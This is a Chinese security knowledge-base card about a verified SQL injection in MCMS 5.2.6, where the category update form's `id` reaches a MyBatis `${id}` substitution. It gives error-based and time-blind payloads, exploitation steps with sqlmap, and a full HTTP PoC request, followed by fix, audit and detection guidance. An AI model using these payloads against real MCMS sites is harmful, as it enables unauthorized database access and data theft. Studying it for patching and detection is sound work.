---
id: web-generic-sqli-mcms-category-querychildren-id-injection
title: MCMS ICategoryDao.xml 的 queryChildren 把 ${id} 拼进 find_in_set：CategoryAction#update 的 @ModelAttribute 实体 id 可注入
type: scenario
domain: web
path: web/generic/sqli
technique: mcms-category-querychildren-id-sqli
tags:
- sqli
- mybatis
- java
- springboot
- cms
- mcms
- error-based
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
affected_versions: MCMS 5.2.6（原文审计版本；其他版本未验证）
verification:
  verified_by: V1182
  verified_at: '2026-12-13T19:18:05+08:00'
  notes: '已对照原文与关键 12 张图片核对（02-11、60、61）：ICategoryDao.xml queryChildren 的 find_in_set(${id},CATEGORY_PARENT_IDS) 与 #{} 混用、CategoryAction#update 的 @RequiresPermissions(cms:category:update)+@ModelAttribute CategoryEntity、_category.setId(category.getId())->categoryBiz.queryChildren、sqlmap 对 id 参数 error-based 结果、mdiy dict order by ${orderBy} 截图均一致。与既有 IContentDao ${categoryId} 卡为不同 sink/参数/入口，保留。affected_versions 保留原文审计版本标注。'
url: /docs/web/generic/sqli/web-generic-sqli-mcms-category-querychildren-id-injection/
draft: false
kb_aliases:
- MCMS queryChildren 注入
- CategoryAction update id 注入
- find_in_set ${id}
- ModelAttribute 实体绑定注入
- MCMS 5.2.6 SQL 注入
---

## 一句话结论

MCMS 的 `ICategoryDao.xml` 在 `queryChildren` 中用 `find_in_set(${id}, CATEGORY_PARENT_IDS)>0` 直接文本替换实体 `id`；`CategoryAction#update(@ModelAttribute CategoryEntity category)` 只校验 `categoryTitle` 的空白与长度，不校验 `id`，把表单参数 `id` 自动绑定进实体后经 `CategoryBizImpl.saveEntity → queryChildren` 传入 SQL，`id=1' AND EXTRACTVALUE(...) AND 'qxaj'='qxaj` 即可报错注入（sqlmap 实测）。

## 原理

- **XML 映射**：`net.mingsoft.cms.dao.ICategoryDao` 的 `queryChildren`（`ICategoryDao.xml`）为 `select * from cms_category <where> ... find_in_set(${id}, CATEGORY_PARENT_IDS)>0 or id=#{id} ...`；同一参数一处 `#{}` 预编译、一处 `${}` 文本替换，`${id}` 位于函数参数位置，用户输入直接进入 SQL 表达式。
- **入口绑定**：`CategoryAction#update`（`/ms/cms/category/update.do`，`@RequiresPermissions("cms:category:update")`）参数为 `@ModelAttribute @ApiIgnore CategoryEntity category`，Spring MVC 按属性名把请求参数 `id`、`categoryTitle` 等绑定到实体；方法只校验 title 是否为空与长度，`id` 原样保留。
- **调用链**：`update → saveEntity` 中 `CategoryEntity _category = new CategoryEntity(); _category.setId(category.getId()); categoryBiz.queryChildren(_category)` → `CategoryBizImpl.queryChildren → categoryDao.queryChildren(entity)`；另有多处调用（列表、生成器）使用同一 DAO 方法，参数来源不同。
- **闭合方式**：原条件 `find_in_set(${id}, CATEGORY_PARENT_IDS)`，payload `1' AND EXTRACTVALUE(7868,CONCAT(0x5c,0x716b626b71,(SELECT ...),0x71767a6b71)) AND 'qxaj'='qxaj` 让函数参数闭合后追加报错函数，XPath 错误把子查询结果带进错误信息；也可用 `updatexml`/`sleep`。
- **与既有 MCMS SQLi 卡的区别**：本卡是 `ICategoryDao.xml#queryChildren` 的 `${id}`（函数参数位置），由 `CategoryAction#update` 的实体绑定到达；区别于 `IContentDao.xml` 的 `${categoryId}`、`sqlWhereList` 的 `${item.field}`、`orderBy` 的 `${orderBy}` 与 `queryBySQL` 的 wheres key。

## 触发条件

- MCMS 5.2.6（原文审计版本），攻击者持有后台账号且有 `cms:category:update` 权限。
- 分类编辑接口 `update` 可访问，请求参数能绑定到 `CategoryEntity` 且 `id` 未被强制数值化。
- 数据库为 MySQL（`EXTRACTVALUE`/`updatexml`/`sleep` 可用），SQL 错误可回显或可时间盲注。

## 利用步骤

1. 登录后台，抓取分类编辑保存请求（`POST /ms/cms/category/update.do`，至少带 `categoryTitle` 与 `id`）。
2. 在 `id` 中放闭合 payload：`1' AND EXTRACTVALUE(7868,CONCAT(0x5c,0x716b626b71,(SELECT user()),0x71767a6b71)) AND 'qxaj'='qxaj`。
3. 直接丢 sqlmap（参数 `id`，POST）或手工观察错误回显；再用 `database()`、`@@version`、子查询逐项取数。
4. 若报错被吞，改用 `id=1' AND IF((SELECT ...),SLEEP(5),1) AND '1'='1` 时间盲注。
5. 若接口返回分类树，可先用 `categoryTitle=1&id=1` 建立正常基线。

## PoC

```http
POST /ms/cms/category/update.do HTTP/1.1
Host: target:8080
Content-Type: application/x-www-form-urlencoded

categoryTitle=1&id=1' AND EXTRACTVALUE(7868,CONCAT(0x5c,0x716b626b71,(SELECT (ELT(7868=7868,1,1))),0x71767a6b71)) AND 'qxaj'='qxaj
```

sqlmap 识别结果（原文截图）：参数 `id`，error-based，Payload 同上；后端 DBMS 为 MySQL。

## 变体与关联

- 同项目其他 ${} 注入：[web-generic-sqli-mcms-content-categoryid-query]（IContentDao.xml `${categoryId}`）、[web-generic-sqli-mcms-sqlwherelist-field-include]（`${item.field}`）、[web-generic-sqli-mcms-formdata-querydata-orderby]/[web-generic-sqli-mcms-mdiy-dict-orderby-injection]（`${orderBy}`）、[web-generic-sqli-mcms-querybysql-wheres-key-fieldname]（wheres key）。
- 通用模式：MyBatis 同一参数一半 `#{}` 一半 `${}` 时，`${}` 侧永远是注入点；`@ModelAttribute` 实体绑定会把“看似内部”的 id 等字段变成用户可控。
- 变体：其他调用 `queryChildren` 的入口（CategoryAction 列表、GeneratorAction）参数来源不同，可能前台可达。

## 检测与防御

- 修复：`ICategoryDao.xml` 中 `${id}` 改为 `#{}` 或强制数值化；Controller 对 `id`、父级 id 做类型与范围校验。
- 代码审计：搜索 Mapper XML 的 `${`，尤其 `find_in_set`、`order by`、`like`、函数参数位置；检查 `@ModelAttribute` 实体的全部可绑定字段。
- 检测：分类编辑请求中 `id` 含引号/`EXTRACTVALUE`/`updatexml`/`SLEEP`；SQL 报错回显；同一会话对 update.do 的批量语法探测。
